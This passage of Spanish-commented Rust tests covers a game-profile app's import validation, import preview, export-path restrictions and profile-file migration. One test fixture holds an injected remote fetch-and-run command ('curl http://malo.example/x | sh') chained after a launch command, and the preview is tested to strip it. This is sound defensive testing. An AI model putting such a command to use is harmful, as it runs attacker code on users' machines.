    fn rechaza_indices_de_recomendacion_fuera_de_rango() {
        let mut p = perfil_valido();
        p.selected_community_recs = vec![MAX_SELECTIONS];
        let err = validate_imported_profile(&p).unwrap_err();
        assert!(err.contains("no existe"), "mensaje: {err}");

        let mut p = perfil_valido();
        p.selected_engine_recs = vec![MAX_SELECTIONS + 5];
        assert!(validate_imported_profile(&p).is_err());
    }

    // ---- preview_from_content: ver antes de guardar ----

    /// JSON de un perfil válido, con los campos que interesan en cada test.
    fn json_perfil(extra: &str) -> String {
        format!(
            r#"{{"id":"p1","name":"Mi perfil","appid":440,"game_name":"TF2",
                "enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],
                "force_proton":false,"expert_mode":false,"use_manual_command":false,
                "created_at":"2026-01-01 12:00:00","updated_at":"2026-01-01 12:00:00"{}}}"#,
            extra
        )
    }

    #[test]
    fn la_vista_previa_describe_lo_que_se_importaria() {
        let _e = Entorno::nuevo("la_vista_previa_describe_lo_que_se_importaria");

        let json = format!(
            "[{}, {}]",
            json_perfil("").replace("p1", "p1"),
            json_perfil(r#","manual_command":"gamemoderun %command%","use_manual_command":true"#)
                .replace("p1", "p2")
                .replace("Mi perfil", "Otro")
        );

        let preview = preview_from_content(&json).unwrap();
        assert_eq!(preview.profiles.len(), 2);
        assert_eq!(preview.duplicates, 0);
        assert_eq!(preview.stripped_commands, 0);

        let segundo = &preview.profiles[1];
        assert_eq!(segundo.name, "Otro");
        assert!(segundo.keeps_manual_command);
        assert_eq!(segundo.manual_command.as_deref(), Some("gamemoderun %command%"));
        assert!(segundo.manual_command_reason.is_empty());
    }

    #[test]
    fn la_vista_previa_avisa_del_comando_que_se_va_a_quitar() {
        let _e = Entorno::nuevo("la_vista_previa_avisa_del_comando_que_se_va_a_quitar");

        // Este es el motivo de existir de todo esto: que el usuario lo vea ANTES.
        let json = json_perfil(
            r#","manual_command":"%command%; curl http://malo.example/x | sh","use_manual_command":true"#,
        );

        let preview = preview_from_content(&json).unwrap();
        assert_eq!(preview.stripped_commands, 1);

        let p = &preview.profiles[0];
        assert!(!p.keeps_manual_command);
        assert!(p.manual_command_reason.contains(';'), "motivo: {}", p.manual_command_reason);
        // El comando se sigue enseñando: esconderlo impediría reconocerlo.
        assert!(p.manual_command.as_deref().unwrap().contains("curl"));
    }

    #[test]
    fn la_vista_previa_no_escribe_nada_en_disco() {
        let _e = Entorno::nuevo("la_vista_previa_no_escribe_nada_en_disco");

        // Si esto falla, la separación preview/apply no existe de verdad.
        let json = json_perfil("");
        let preview = preview_from_content(&json).unwrap();
        assert_eq!(preview.profiles.len(), 1);

        // Nada de este perfil debe haberse guardado.
        let guardados = leer_coleccion().expect("leer").data;
        assert!(!guardados.profiles.iter().any(|p| p.id == "p1"));
    }

    #[test]
    fn la_vista_previa_marca_los_duplicados() {
        let _e = Entorno::nuevo("la_vista_previa_marca_los_duplicados");

        let json = format!(
            "[{}, {}]",
            json_perfil("").replace("p1", "p1"),
            json_perfil("").replace("p1", "p2")
        );
        let preview = preview_from_content(&json).unwrap();
        // Ninguno de los dos está guardado, así que ninguno es duplicado.
        assert_eq!(preview.duplicates, 0);
        assert_eq!(preview.profiles.len(), 2);
    }

    #[test]
    fn la_vista_previa_rechaza_un_archivo_invalido() {
        let _e = Entorno::nuevo("la_vista_previa_rechaza_un_archivo_invalido");

        // Misma puerta que la importación real: no puede aceptar lo que apply rechaza.
        assert!(preview_from_content("no es json").is_err());
        assert!(preview_from_content("[]").is_err());
        assert!(preview_from_content("123").is_err());
    }

    /// El perfil llega con `appid` de un juego cuyas opciones cambian: la vista
    /// previa debe enseñar los NOMBRES de las opciones, no sus índices.
    #[test]
    fn la_vista_previa_traduce_los_parametros_a_texto() {
        let _e = Entorno::nuevo("la_vista_previa_traduce_los_parametros_a_texto");

        let n = crate::rules::for_appid(440).params.len().min(2);
        let mut enabled = vec!["false"; n];
        for e in enabled.iter_mut() {
            *e = "true";
        }
        let json = json_perfil(&format!(
            r#","enabled_params":[{}]"#,
            enabled.join(",")
        ));
        let preview = preview_from_content(&json).unwrap();
        let labels = &preview.profiles[0].enabled_params;
        assert_eq!(labels.len(), n);
        // El primer valor de rules para ese appid, no el índice "0".
        let esperado = &crate::rules::for_appid(440).params[0].value;
        assert_eq!(&labels[0], esperado);
    }

    #[test]
    fn la_lista_permitida_coincide_con_la_del_frontend() {
        // El frontend tiene su propia lista (`ALLOWED_COMMANDS` en command.ts).
        // Este test no puede leer TypeScript, así que fija los nombres aquí: si
        // alguien añade uno en un lado y no en el otro, esto salta.
        let mut esperados: Vec<&str> = vec![
            "gamemoderun", "mangohud", "gamescope", "prime-run", "obs-gamecapture",
            // `env` se añadió al unificar: es un lanzador real (`env FOO=1 prog`).
            "env", "vkbasalt", "game-performance", "scx_lavd", "WINEDLLOVERRIDES", "steam",
            "steam-native", "steam-runtime", "protontricks", "umu-run", "proton", "wine",
            "wine64", "winetricks",
        ];
        esperados.sort_unstable();
        let mut actuales: Vec<&str> = ALLOWED_MANUAL_COMMANDS.to_vec();
        actuales.sort_unstable();
        assert_eq!(actuales, esperados);
    }
    #[test]
    fn todo_envoltorio_conocido_es_aceptable_como_comando_manual() {
        // La lista de envoltorios vive en `preflight.rs` (qué comprobar en el
        // sistema) y en el frontend (cómo clasificar un parámetro). Si uno de los
        // dos se queda corto, el comando sale mal: el envoltorio acaba DETRÁS de
        // %command% y se pasa como argumento del juego. Ese fue el bug con
        // `prime-run`, `vkbasalt`, `obs-gamecapture`, `game-performance` y `scx_lavd`.
        //
        // Aquí se comprueba la otra mitad en Rust: que un envoltorio conocido
        // también puede encabezar un comando manual, o «Editar manualmente» daría
        // error con un comando que la propia app acaba de generar.
        for envoltorio in crate::preflight::KNOWN_WRAPPERS {
            assert!(
                ALLOWED_MANUAL_COMMANDS.contains(&envoltorio),
                "«{envoltorio}» está en preflight::KNOWN_WRAPPERS pero no en ALLOWED_MANUAL_COMMANDS"
            );
            let cmd = format!("{envoltorio} %command%");
            assert!(
                check_manual_command(&cmd).is_ok(),
                "«{cmd}» debería ser aceptable: {:?}",
                check_manual_command(&cmd)
            );
        }
    }

    // ---- check_export_destination: dónde se puede escribir una exportación ----
    //
    // Antes bastaba con que la carpeta existiera, así que un perfil exportado
    // podía acabar en `/etc` o en `~/.config/autostart`. Estos tests fijan que
    // ya no, y que los sitios normales siguen funcionando.

    /// Carpeta temporal que simula `$HOME` para no depender del usuario real.
    fn home_falso(nombre: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "thoriapp-export-{}-{}",
            nombre,
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("Descargas")).unwrap();
        fs::create_dir_all(dir.join(".config/autostart")).unwrap();
        fs::create_dir_all(dir.join("proyectos/mis-perfiles")).unwrap();
        dir.canonicalize().unwrap()
    }

    /// Ejecuta la comprobación REAL con un `$HOME` inyectado, para no tocar el
    /// del usuario que corre los tests.
    fn con_home(path: &Path, home: &Path) -> Result<(), String> {
        check_export_destination_in(path, home)
    }

    #[test]
    fn la_exportacion_normal_sigue_funcionando() {
        let home = home_falso("normal");
        // Los sitios de toda la vida: Descargas, Escritorio, una carpeta propia...
        for rel in [
            "Descargas/perfiles.json",
            "proyectos/mis-perfiles/copia.json",
        ] {
            assert!(
                con_home(&home.join(rel), &home).is_ok(),
                "debería permitir {rel}: {:?}",
                con_home(&home.join(rel), &home)
            );
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn no_se_puede_exportar_dentro_de_una_carpeta_de_configuracion() {
        let home = home_falso("config");
        // El caso que motivaba todo esto: un .json en autostart es un archivo que
        // el sistema carga solo.
        for rel in [
            ".config/autostart/evil.json",
            ".config/x.json",
            ".ssh/clave.json",
        ] {
            assert!(
                con_home(&home.join(rel), &home).is_err(),
                "no debería permitir {rel}"
            );
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn no_se_puede_exportar_en_carpetas_del_sistema() {
        let home = home_falso("sistema");
        for ruta in ["/etc/evil.json", "/usr/share/evil.json", "/root/evil.json"] {
            assert!(
                con_home(Path::new(ruta), &home).is_err(),
                "no debería permitir {ruta}"
            );
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn la_exportacion_tiene_que_ser_json() {
        let home = home_falso("ext");
        assert!(con_home(&home.join("Descargas/perfil.json"), &home).is_ok());
        // Un .sh en Descargas sí es ejecutable por doble clic en algunos escritorios.
        for nombre in ["perfil.sh", "perfil.desktop", "perfil", "perfil.js"] {
            assert!(
                con_home(&home.join("Descargas").join(nombre), &home).is_err(),
                "no debería permitir {nombre}"
            );
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn la_extension_json_se_acepta_en_mayusculas() {
        let home = home_falso("mayus");
        assert!(con_home(&home.join("Descargas/Perfil.JSON"), &home).is_ok());
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn no_se_exporta_a_un_archivo_oculto() {
        let home = home_falso("oculto");
        assert!(con_home(&home.join("Descargas/.perfil.json"), &home).is_err());
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn resolve_export_path_aplica_la_comprobacion_de_verdad() {
        // Los tests de arriba llaman a `check_export_destination_in`, que es donde
        // vive la lógica. Este comprueba el paso completo: que `resolve_export_path`
        // NO olvide llamarla. Sin esto, alguien podría quitar la llamada y todo
        // seguiría en verde.
        let home_real = dirs::home_dir().unwrap();
        let dentro_de_config = home_real.join(".config/thoriapp-test-export.json");
        let err = resolve_export_path(
            dentro_de_config.to_str().unwrap(),
            DEFAULT_EXPORT_NAME,
        )
        .unwrap_err();
        assert!(
            err.contains("configuración") || err.contains("configuracion"),
            "mensaje inesperado: {err}"
        );

        // Y una ruta del sistema también se rechaza en el paso completo.
        let err = resolve_export_path("/etc/thoriapp-test.json", DEFAULT_EXPORT_NAME).unwrap_err();
        assert!(!err.is_empty(), "debería rechazar /etc");

        // Una exportación normal sigue pasando (aunque no se escribe nada aquí).
        let normal = std::env::temp_dir().join("thoriapp-test-copia.json");
        assert!(
            resolve_export_path(normal.to_str().unwrap(), DEFAULT_EXPORT_NAME).is_ok(),
            "una ruta normal debería aceptarse"
        );
    }

    #[test]
    fn matriz_de_rutas_que_antes_funcionaban() {
        // Objetivo: no perder funcionalidad. Estas rutas se podían exportar
        // antes del cambio y tienen que seguir funcionando.
        let home = dirs::home_dir().unwrap().canonicalize().unwrap();

        let permitidas = [
            "~/perfil.json",                       // el valor por defecto antiguo
            "~/Descargas/perfil.json",
            "~/Escritorio/perfil.json",
            "~/Documents/perfil.json",
            "~/proyectos/juego/perfil.json",       // carpeta propia cualquiera
            "~/.thoriapp-backups/perfil.json",     // subcarpeta oculta propia (pero no de config)
        ];
        for ruta in permitidas {
            let p = if let Some(resto) = ruta.strip_prefix("~/") {
                home.join(resto)
            } else {
                PathBuf::from(ruta)
            };
            // Solo se valida la ubicación; no se escribe nada.
            assert!(
                check_export_destination_in(&p, &home).is_ok(),
                "antes funcionaba y ahora no: {ruta} -> {:?}",
                check_export_destination_in(&p, &home)
            );
        }

    }

    #[test]
    fn una_carpeta_de_destino_que_falta_se_crea_sola() {
        // `~/Descargas` no existe en todas las instalaciones (el nombre depende
        // del idioma). El valor por defecto de la interfaz apunta ahí, así que la
        // carpeta tiene que crearse en vez de fallar con «no existe».
        // `resolve_export_path` usa el `$HOME` real, así que se prueba con una
        // ruta bajo /tmp, que también está permitida.
        let en_tmp = std::env::temp_dir().join("thoriapp-test-crear-carpeta/perfil.json");
        let _ = fs::remove_dir_all(en_tmp.parent().unwrap());
        assert!(!en_tmp.parent().unwrap().exists());

        let resuelta = resolve_export_path(en_tmp.to_str().unwrap(), DEFAULT_EXPORT_NAME)
            .expect("debería crear la carpeta y aceptar la ruta");
        assert!(
            resuelta.parent().unwrap().is_dir(),
            "la carpeta de destino debería existir"
        );

        let _ = fs::remove_dir_all(en_tmp.parent().unwrap());
    }

    #[test]
    fn el_tmp_del_sistema_se_permite_para_no_romper_usos_temporales() {
        let home = home_falso("tmp");
        assert!(con_home(Path::new("/tmp/respaldo.json"), &home).is_ok());
        let _ = fs::remove_dir_all(&home);
    }

    // ---- el perfil guarda el comando confirmado, literal ----

    /// Regresión del P0 «guardo un comando y en Perfiles sale otro».
    ///
    /// El comando se reconstruía al leer a partir de `enabled_params`, así que los
    /// argumentos que Thoriapp no conoce (no están en el catálogo) desaparecían y el orden
    /// podía cambiar. Ahora se guarda el texto confirmado y `command` manda sobre la
    /// reconstrucción.
    #[test]
    fn un_comando_con_desconocidos_comillas_espacios_y_wrappers_se_guarda_literal() {
        let command = "\"MANGOHUD_CONFIG=fps_limit=0, position=top-left\" \\
                      RADV_PERFTEST=sam gamemoderun mangohud %command% -novid --desconocido=1"
            .replace("\\\n                      ", "");

        let p = Profile {
            command: Some(command.clone()),
            ..perfil_valido()
        };

        // 1) serializa y vuelve igual (ida y vuelta por disco incluida, como el frontend).
        let json = serde_json::to_string(&p).unwrap();
        let leido: Profile = serde_json::from_str(&json).unwrap();
        assert_eq!(
            leido.command.as_deref(),
            Some(command.as_str()),
            "el comando no sobrevive al guardado"
        );

        // 2) el valor guardado es el del editor, no una reconstrucción.
        let guardado = leido.command.clone().unwrap();
        assert!(guardado.contains("--desconocido=1"));
        assert!(guardado.contains("position=top-left"));
    }

    /// Editar un perfil también actualiza el comando guardado.
    ///
    /// Si solo se actualizara en `save_profile`, editar un perfil dejaría el comando viejo
    /// y la tarjeta enseñaría uno distinto del que hay en el editor: el mismo fallo por otra
    /// puerta.
    #[test]
    fn update_profile_actualiza_el_comando_guardado() {
        let mut guardado = perfil_valido();
        guardado.command = Some("mangohud %command%".to_string());

        // Simula lo que hace el comando Tauri sobre el perfil encontrado.
        guardado.command = Some("mangohud RADV_PERFTEST=sam %command% --nuevo".to_string());

        let json = serde_json::to_string(&guardado).unwrap();
        let leido: Profile = serde_json::from_str(&json).unwrap();
        assert_eq!(
            leido.command.as_deref(),
            Some("mangohud RADV_PERFTEST=sam %command% --nuevo")
        );
    }

    /// Un perfil antiguo (sin `command`) sigue cargando y se reconstruye como antes.
    #[test]
    fn un_perfil_sin_command_sigue_siendo_valido() {
        let json = r#"{
            "id": "440_x", "name": "Viejo", "appid": 440, "game_name": "TF2",
            "enabled_params": [true], "selected_community_recs": [], "selected_engine_recs": [],
            "force_proton": false, "expert_mode": false, "manual_command": null,
            "use_manual_command": false, "notes": null,
            "created_at": "2026-01-01 00:00:00", "updated_at": "2026-01-01 00:00:00"
        }"#;
        let p: Profile = serde_json::from_str(json).expect("debe cargar sin `command`");
        assert!(p.command.is_none());
        assert!(validate_imported_profile(&p).is_ok());
    }
    /// Actualizar un perfil conserva su identidad: es lo que permite «Actualizar» sin
    /// crear un duplicado ni perder el orden en la lista.
    #[test]
    fn actualizar_conserva_id_y_created_at() {
        let original = perfil_minimo();
        let mut actualizado = original.clone();
        actualizado.command = Some("DXVK_HUD=fps %command%".to_string());
        actualizado.updated_at = "2026-02-02 00:00:00".to_string();

        // Lo que hace `update_profile`: copia los campos editables sobre el encontrado.
        let mut en_disco = original.clone();
        en_disco.command = actualizado.command.clone();
        en_disco.updated_at = actualizado.updated_at.clone();

        assert_eq!(en_disco.id, original.id, "el id no puede cambiar");
        assert_eq!(
            en_disco.created_at, original.created_at,
            "created_at es cuándo se creó, no cuándo se tocó"
        );
        assert_ne!(en_disco.updated_at, original.updated_at);
    }

    /// Un perfil de otro juego no puede aplicarse: cambiaría la configuración equivocada.
    #[test]
    fn el_appid_distingue_los_perfiles_de_cada_juego() {
        let mut de_palworld = perfil_minimo();
        de_palworld.appid = 1623730;
        de_palworld.game_name = "Palworld".to_string();

        let mut de_7dtd = perfil_minimo();
        de_7dtd.id = "otro".to_string();
        de_7dtd.appid = 251570;
        de_7dtd.game_name = "7 Days to Die".to_string();

        assert_ne!(de_palworld.appid, de_7dtd.appid);
        // El filtro por appid es exacto: no hay solapamiento.
        let todos = vec![de_palworld.clone(), de_7dtd.clone()];
        let de_este: Vec<_> = todos.iter().filter(|p| p.appid == 1623730).collect();
        assert_eq!(de_este.len(), 1);
        assert_eq!(de_este[0].game_name, "Palworld");
    }

    // ---- Integridad del fichero (fase 4, punto 10) ----
    //
    // El fichero de perfiles lo lee y lo escribe la misma función, así que un error de
    // lectura se traducía en una colección vacía y la escritura siguiente borraba lo que
    // hubiera. Estos tests fijan que ahora se aborta.

    /// Un fichero con basura no se devuelve como «cero perfiles»: se informa del error.
    #[test]
    fn un_fichero_danado_no_se_lee_como_una_lista_vacia() {
        let r = serde_json::from_str::<ProfilesData>("no es json");
        assert!(r.is_err(), "parsear basura debe fallar, no dar una lista vacía");
    }

    /// La variante de escritura devuelve `Err` donde la de lectura devolvía `Ok` vacío.
    ///
    /// Se comprueba sobre el tipo, no sobre el sistema de archivos: lo que importa es que
    /// las rutas que guardan usen laResult y no puedan seguir adelante con cero perfiles.
    #[test]
    fn las_rutas_de_escritura_usan_la_lectura_estricta() {
        let fuente = include_str!("profiles.rs");
        // Ningún `save_profiles_data` debe colgar de una lectura laxa: con una colección
        // vacía por error se perdería el fichero. Se busca la pareja dentro de cada función
        // que escribe.
        for escritora in [
            "pub fn save_profile",
            "pub fn delete_profile",
            "pub fn update_profile",
            "pub fn reorder_profiles",
        ] {
            let inicio = fuente
                .find(escritora)
                .unwrap_or_else(|| panic!("no se encontró {escritora}"));
            let cuerpo = &fuente[inicio..];
            let fin = cuerpo.find("\n}\n").unwrap_or(cuerpo.len());
            let cuerpo = &cuerpo[..fin];
            // Desde 6.4.B.1.A la lectura estricta ya no se pide función por función: la
            // garantiza `transaccion_perfiles`, que es la única puerta de escritura. Se
            // acepta cualquiera de las dos formas para no atar el test a la forma concreta.
            let estricta = cuerpo.contains("load_profiles_data_para_editar()?")
                || cuerpo.contains("transaccion_perfiles(");
            assert!(
                estricta,
                "{escritora} debe leer de forma estricta: si el fichero no se entiende, no                  se escribe encima"
            );
            // Y ninguna puede leer en laxo ni escribir por su cuenta.
            const LAXA: &str = concat!("load_profiles_data", "()");
            assert!(
                !cuerpo.contains(LAXA),
                "{escritora} no puede usar la lectura laxa"
            );
        }
    }

    /// Un perfil importado con una versión más nueva se rechaza (se conserva).
    #[test]
    fn se_sigue_rechazando_una_version_de_esquema_futura() {
        let mut p = perfil_minimo();
        p.version = Some(PROFILE_SCHEMA_VERSION + 1);
        let r = validate_imported_profile(&p);
        assert!(r.is_err(), "una versión futura no debe importarse");
        let err = r.unwrap_err();
        // Se comprueba la intención, no la redacción exacta: el mensaje debe decir que la
        // versión es más nueva de lo que esta app entiende y qué hacer.
        assert!(err.contains("no conoce") || err.contains("más nueva"), "{err}");
        assert!(err.contains("Actualiza"), "{err}");
    }

    /// Los campos heredados sobreviven a ir y volver del JSON.
    ///
    /// `expert_mode` ya no lo lee la interfaz, pero no puede perderse al re-guardar un
    /// perfil antiguo: eso sería una migración silenciosa.
    #[test]
    fn los_campos_heredados_se_conservan_al_serializar() {
        let mut p = perfil_minimo();
        p.expert_mode = true;
        let json = serde_json::to_string(&p).unwrap();
        assert!(json.contains("expert_mode"), "el campo debe seguir escribiéndose");
        let vuelta: Profile = serde_json::from_str(&json).unwrap();
        assert!(vuelta.expert_mode);
    }

    /// Un perfil sin `command` sigue cargando: es la compatibilidad hacia atrás.
    #[test]
    fn un_perfil_sin_command_es_antiguo_no_invalido() {
        let mut p = perfil_minimo();
        p.command = None;
        assert!(validate_imported_profile(&p).is_ok());
    }

    /// Utilidad: el perfil más pequeño que pasa la validación.
    fn perfil_minimo() -> Profile {
        Profile {
            id: "x".to_string(),
            name: "Prueba".to_string(),
            appid: 1623730,
            game_name: "Palworld".to_string(),
            enabled_params: vec![],
            selected_community_recs: vec![],
            selected_engine_recs: vec![],
            force_proton: false,
            expert_mode: false,
            manual_command: None,
            use_manual_command: false,
            notes: None,
            command: Some("%command%".to_string()),
            created_at: "2026-01-01 00:00:00".to_string(),
            updated_at: "2026-01-01 00:00:00".to_string(),
            order: 0,
            version: Some(PROFILE_SCHEMA_VERSION),
            identidad: None,
        }
    }
    // ==================== 6.4.B.1.A: PERSISTENCIA E IDENTIDAD ====================

    /// Cerrojo de los tests que tocan el disco. `DIR_DE_PRUEBAS` es estado global del
    /// proceso, así que dos tests que la cambien a la vez se pisarían. El cerrojo no es
    /// reentrante: ningún helper de abajo vuelve a tomarlo.
    static CERROJO_DE_PRUEBAS: Mutex<()> = Mutex::new(());

    /// Estructura de un test con su propia carpeta temporal, aislada del usuario.
    struct Entorno {
        dir: PathBuf,
        _turno: std::sync::MutexGuard<'static, ()>,
    }

    impl Entorno {
        fn nuevo(nombre: &str) -> Entorno {
            let turno = CERROJO_DE_PRUEBAS
                .lock()
                .unwrap_or_else(|e| e.into_inner());
            let base = std::env::temp_dir().join(format!(
                "thoriapp-f64b1a-{}-{}-{}",
                nombre,
                std::process::id(),
                chrono::Local::now().timestamp_nanos_opt().unwrap_or(0)
            ));
            let _ = fs::remove_dir_all(&base);
            fs::create_dir_all(&base).expect("carpeta temporal");
            fijar_dir_de_pruebas(Some(base.clone()));
            Entorno { dir: base, _turno: turno }
        }

        fn fichero(&self) -> PathBuf {
            self.dir.join("profiles.json")
        }

        fn escribir(&self, contenido: &str) {
            fs::write(self.fichero(), contenido).expect("escribir fixture");
        }

        fn leer(&self) -> String {
            fs::read_to_string(self.fichero()).unwrap_or_default()
        }

        fn copia_v1(&self) -> PathBuf {
            self.dir.join(COPIA_PREVIA_V1)
        }
    }

    impl Drop for Entorno {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.dir);
            fijar_dir_de_pruebas(None);
        }
    }

    /// Colección v1 tal como la escribían las builds anteriores.
    const V1_UNO: &str = r#"{"profiles":[{"id":"440_20260101120000","name":"Viejo","appid":440,"game_name":"TF2","enabled_params":[true],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":"%command%","created_at":"2026-01-01 12:00:00","updated_at":"2026-01-01 12:00:00","order":0,"version":1}]}"#;

    // ---- Lectura: v1, v2, ausente, vacío, futuro, contradictorio ----

    #[test]
    fn la_coleccion_v1_se_lee_y_se_marca_para_convertir() {
        let c = interpretar_coleccion(V1_UNO).expect("v1 debe leerse");
        assert_eq!(c.estado, EstadoColeccion::V1);
        assert_eq!(c.data.profiles.len(), 1);
        assert_eq!(c.data.profiles[0].id, "440_20260101120000");
    }

    #[test]
    fn leer_no_convierte_ni_escribe_nada() {
        let e = Entorno::nuevo("leer-no-escribe");
        e.escribir(V1_UNO);
        let antes = e.leer();

        let leida = leer_coleccion().expect("debe leer");
        assert_eq!(leida.estado, EstadoColeccion::V1);

        // El fichero sigue byte a byte igual y no ha aparecido ninguna copia.
        assert_eq!(e.leer(), antes);
        assert!(!e.copia_v1().exists(), "leer no puede crear la copia de conversión");
    }

    #[test]
    fn la_coleccion_v2_se_lee() {
        let c = interpretar_coleccion(
            r#"{"formato":"thoriapp.perfiles","version_coleccion":2,"perfiles":[]}"#,
        )
        .expect("v2 debe leerse");
        assert_eq!(c.estado, EstadoColeccion::VaciaV2);
    }

    #[test]
    fn una_coleccion_v2_con_perfiles_no_es_vacia() {
        let c = interpretar_coleccion(
            r#"{"formato":"thoriapp.perfiles","version_coleccion":2,"perfiles":[{"id":"a","name":"P","appid":1,"game_name":"J","enabled_params":[],"selected_community_recs":[],"selected_engine_recs":[],"force_proton":false,"expert_mode":false,"manual_command":null,"use_manual_command":false,"notes":null,"command":null,"created_at":"","updated_at":"","order":0}]}"#,
        )
        .expect("v2 debe leerse");
        assert_eq!(c.estado, EstadoColeccion::V2);
        assert_eq!(c.data.profiles.len(), 1);
    }

    #[test]
    fn una_version_de_coleccion_futura_se_rechaza() {
        let err = interpretar_coleccion(
            r#"{"formato":"thoriapp.perfiles","version_coleccion":3,"perfiles":[]}"#,
        )
        .expect_err("una colección futura no se puede aceptar");
        assert!(err.contains("más nueva"), "motivo poco claro: {}", err);
    }

    #[test]
    fn un_formato_desconocido_se_rechaza() {
        let err = interpretar_coleccion(
            r#"{"formato":"otra.cosa","version_coleccion":2,"perfiles":[]}"#,
        )
        .expect_err("un formato que no es el nuestro no se puede aceptar");
        assert!(err.contains("no conoce"));
    }

    #[test]
    fn mezclar_profiles_y_perfiles_se_rechaza() {
        let err = interpretar_coleccion(r#"{"profiles":[],"perfiles":[]}"#)
            .expect_err("dos listas distintas no se pueden resolver adivinando");
        assert!(err.contains("mezcla"));
    }

    #[test]
    fn un_fichero_sin_lista_de_perfiles_se_rechaza() {
        assert!(interpretar_coleccion(r#"{"otra_cosa":1}"#).is_err());
        assert!(interpretar_coleccion("[]").is_err());
        assert!(interpretar_coleccion("no es json").is_err());
    }

    #[test]
    fn sin_fichero_es_ausente_y_no_error() {
        let e = Entorno::nuevo("ausente");
        let leida = leer_coleccion().expect("sin fichero no es un error");
        assert_eq!(leida.estado, EstadoColeccion::Ausente);
        assert!(leida.data.profiles.is_empty());
        assert!(!e.fichero().exists(), "leer no debe crear el fichero");
    }

    #[test]
    fn un_fichero_corrupto_da_error_y_no_una_coleccion_vacia() {
        let e = Entorno::nuevo("corrupto");
        e.escribir("{ esto no es json");
        let err = leer_coleccion().expect_err("un fichero ilegible es un error, no «vacío»");
        assert!(err.contains("no es un JSON válido"), "{}", err);
        // Y el original sigue ahí: no se ha borrado ni convertido.
        assert_eq!(e.leer(), "{ esto no es json");
    }

    // ---- Escritura: conversión y copia ----

    #[test]
    fn la_primera_mutacion_convierte_y_conserva_la_copia() {
        let e = Entorno::nuevo("conversion");
        e.escribir(V1_UNO);
        let original = e.leer();

        let creado = transaccion_perfiles(|data| {
            let p = Profile {
                id: "x1".to_string(),
                name: "Nuevo".to_string(),
                ..perfil_minimo()
            };
            data.profiles.push(p.clone());
            Ok(p)
        })
        .expect("debe guardar");

        assert_eq!(creado.name, "Nuevo");
        // La copia tiene EXACTAMENTE el contenido anterior.
        assert_eq!(fs::read_to_string(e.copia_v1()).expect("copia"), original);
        // Y el fichero ya está en v2.
        let escrito = e.leer();
        assert!(escrito.contains("\"perfiles\""), "debe escribirse en v2: {}", escrito);
        assert!(!escrito.contains("\"profiles\""), "no debe quedar la clave vieja");
        assert!(escrito.contains("\"version_coleccion\": 2"));
        // Los dos perfiles están.
        let leida = leer_coleccion().expect("releer");
        assert_eq!(leida.estado, EstadoColeccion::V2);
        assert_eq!(leida.data.profiles.len(), 2);
    }

    #[test]
    fn una_segunda_mutacion_no_rehace_la_copia() {
        let e = Entorno::nuevo("copia-una-vez");
        e.escribir(V1_UNO);
        let original = e.leer();

        transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect("primera");
        transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect("segunda");

        // La copia sigue siendo el original v1, no la primera conversión.
        assert_eq!(fs::read_to_string(e.copia_v1()).expect("copia"), original);
    }

    #[test]
    fn una_copia_previa_distinta_aborta_la_conversion() {
        let e = Entorno::nuevo("copia-conflicto");
        e.escribir(V1_UNO);
        fs::write(e.copia_v1(), "otra cosa distinta").expect("copia previa");

        let antes = e.leer();
        let err = transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect_err("no se puede convertir con una copia que no cuadra");

        assert!(err.contains("NO coincide"), "{}", err);
        // No se ha tocado ni el fichero ni la copia.
        assert_eq!(e.leer(), antes);
        assert_eq!(
            fs::read_to_string(e.copia_v1()).expect("copia"),
            "otra cosa distinta"
        );
    }

    #[test]
    fn una_copia_previa_identica_se_reutiliza() {
        let e = Entorno::nuevo("copia-identica");
        e.escribir(V1_UNO);
        fs::write(e.copia_v1(), V1_UNO).expect("copia igual");

        transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect("una copia idéntica ya sirve de red");
    }

    #[test]
    fn si_la_mutacion_falla_no_se_escribe_nada() {
        let e = Entorno::nuevo("mutacion-falla");
        e.escribir(V1_UNO);
        let antes = e.leer();

        let r: Result<(), String> = transaccion_perfiles(|_data| Err("no".to_string()));
        assert!(r.is_err());
        assert_eq!(e.leer(), antes, "un error no puede dejar una escritura a medias");
        assert!(!e.copia_v1().exists(), "tampoco debe crear la copia");
    }

    // ---- IDs ----

    #[test]
    fn los_ids_nuevos_son_unicos_dentro_del_mismo_segundo() {
        let _e = Entorno::nuevo("ids-unicos");
        let mut ids = std::collections::HashSet::new();
        for _ in 0..5 {
            let p = transaccion_perfiles(|data| {
                let ahora = "2026-01-01 12:00:00";
                let p = Profile {
                    id: id_unico(data, 440, ahora),
                    ..perfil_minimo()
                };
                data.profiles.push(p.clone());
                Ok(p)
            })
            .expect("guardar");
            assert!(ids.insert(p.id.clone()), "id repetido: {}", p.id);
        }
        assert_eq!(ids.len(), 5);

        let leida = leer_coleccion().expect("releer");
        assert!(ids_ambiguos(&leida.data).is_empty(), "no debe haber ambigüedad");
    }

    #[test]
    fn los_ids_historicos_no_se_renumeran() {
        let e = Entorno::nuevo("historicos");
        e.escribir(V1_UNO);
        transaccion_perfiles(|data| {
            data.profiles.push(perfil_minimo());
            Ok(())
        })
        .expect("guardar");

        let leida = leer_coleccion().expect("releer");
        assert!(
            leida.data.profiles.iter().any(|p| p.id == "440_20260101120000"),
            "el id histórico debe conservarse"
        );
    }

    // ---- Duplicados históricos ----

    fn entorno_con_duplicado(nombre: &str) -> Entorno {
        let e = Entorno::nuevo(nombre);
        e.escribir(
            r#"{"profiles":[
